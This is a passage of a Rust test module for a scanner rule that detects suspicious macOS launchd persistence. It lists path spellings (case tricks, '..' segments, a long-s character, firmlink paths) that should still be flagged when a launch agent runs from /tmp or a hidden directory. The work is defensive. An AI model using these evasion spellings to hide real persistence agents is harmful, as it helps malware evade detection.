            Some((".cargo", true))
        ));
        assert!(matches!(
            hidden_component("/Applications/X.app/.cargo/evil"),
            Some((".cargo", false))
        ));
        assert!(matches!(
            hidden_component("/Users/alice/Library/.cache/update"),
            Some((".cache", false))
        ));
        assert_eq!(hidden_component("/usr/local/bin/tool"), None);
        // A relative `..` is not a hidden component.
        assert_eq!(hidden_component("/usr/local/../bin/tool"), None);
    }

    #[test]
    fn spelled_paths() {
        // launchd runs all of these from /tmp or a hidden dir (§5.2, #431).
        let flagged = [
            "/TMP/x",
            "/Tmp/x",
            "//tmp/x",
            "/./tmp/x",
            "/usr/../tmp/x",
            "/private/../tmp/x",
            "/System/Volumes/Data/private/tmp/x",
            "/Volumes/Macintosh HD/tmp/x",
            "/Userſ/Shared/x",
            "/Library/CACHES/x",
            "/Users/me/.cargo/../.evil/x",
            "/tmp/link/../../Users/me/.local/bin/x",
            "/TMP/a/../../usr/local/bin/x",
            "/Users/me/./Library/.cache/x",
            "/Applications/X.app/.cargo/x",
        ];
        let clean = [
            "/usr/local/bin/x",
            "/Users/me/.cargo/bin/x",
            "/Users/me/./.cargo/bin/x",
            "/users/me/.CARGO/bin/x",
            "/usr/../usr/local/bin/x",
        ];
        let flags = |exe: &str| {
            let body = format!(
                r#"<plist version="1.0"><dict>
                <key>Label</key><string>com.example.x</string>
                <key>Program</key><string>{exe}</string>
                <key>RunAtLoad</key><true/><key>KeepAlive</key><true/>
                </dict></plist>"#
            );
            eval("/Library/LaunchAgents/com.example.x.plist", body.as_bytes())
                .unwrap()
                .is_some_and(|s| s.description.contains("unusual location"))
        };
        for p in flagged {
            assert!(flags(p), "{p}");
        }
        for p in clean {
            assert!(!flags(p), "{p}");
        }
    }

    #[test]
    fn a_truncated_plist_is_not_applicable_not_clean() {
        let c = ScanContext {
            path: PathBuf::from("/Library/LaunchDaemons/huge.plist"),
            content: Some(ORDINARY.to_vec()),
            truncated: true,
            file_len: Some(64 * 1024 * 1024),
            ..Default::default()
        };
        assert!(matches!(
            LaunchdPersistenceRule.evaluate(&c),
            Err(RuleOutcome::NotApplicable)
        ));
    }

    #[test]
    fn non_launchd_plist_does_not_apply() {
        let info = br#"<plist version="1.0"><dict>
            <key>CFBundleExecutable</key><string>Thing</string>
        </dict></plist>"#;
        assert!(matches!(
            eval("/Applications/Thing.app/Contents/Other.plist", info),
            Ok(None)
        ));
    }

    #[test]
    fn unparseable_dot_plist_is_not_applicable_not_clean() {
        assert!(matches!(
            eval(
                "/Library/LaunchDaemons/broken.plist",
                b"\x00\x01 not a plist \xff"
            ),
            Err(RuleOutcome::NotApplicable)
        ));
    }

    #[test]
    fn non_plist_file_is_simply_no_match() {
        assert!(matches!(
            eval("/usr/local/bin/tool", b"#!/bin/sh\necho hi\n"),
            Ok(None)
        ));
    }

    fn truncated_ctx(path: &str, body: &[u8]) -> ScanContext {
        ScanContext {
            truncated: true,
            ..ctx(path, body)
        }
    }

    /// Content that can't parse as a plist even from a prefix — nothing past
    /// the cap could change that.
    #[test]
    fn covers_truncation_true_for_non_plist_prefixes() {
        assert!(LaunchdPersistenceRule.covers_truncation(&truncated_ctx("x", b"\xfe\xed\xfa\xcf")));
        assert!(LaunchdPersistenceRule.covers_truncation(&truncated_ctx("x", b"plain text\n")));
        let strings = utf16("\"key\" = \"value\";\n", false, true);
        assert!(LaunchdPersistenceRule.covers_truncation(&truncated_ctx("x", &strings)));
    }

    #[test]
    fn covers_truncation_false_for_a_utf16_xml_prefix() {
        let xml = utf16("<?xml version=\"1.0\"?><plist>", true, true);
        assert!(!LaunchdPersistenceRule.covers_truncation(&truncated_ctx("x", &xml)));
    }

    /// A truncated prefix that does look like a plist (any of the forms
    /// `plist::could_be_plist` recognizes) might hide the deciding keys past
    /// the cap — not covered.
    #[test]
    fn covers_truncation_false_for_plist_looking_prefixes() {
        assert!(!LaunchdPersistenceRule
            .covers_truncation(&truncated_ctx("x", b"<?xml version=\"1.0\"?><plist>")));
        assert!(!LaunchdPersistenceRule
            .covers_truncation(&truncated_ctx("x", b"   \n<plist version=\"1.0\">")));
        let mut bom_prefixed = vec![0xEF, 0xBB, 0xBF];
        bom_prefixed.extend_from_slice(b"<plist>");
        assert!(!LaunchdPersistenceRule.covers_truncation(&truncated_ctx("x", &bom_prefixed)));
        assert!(!LaunchdPersistenceRule.covers_truncation(&truncated_ctx("x", b"bplist00")));
    }

    #[test]
    fn unreadable_content_is_not_applicable() {
        let c = ScanContext {
            path: PathBuf::from("/Library/LaunchDaemons/x.plist"),
            content: None,
            file_len: None,
            ..Default::default()
        };
        assert!(matches!(
            LaunchdPersistenceRule.evaluate(&c),
            Err(RuleOutcome::NotApplicable)
        ));
    }
}
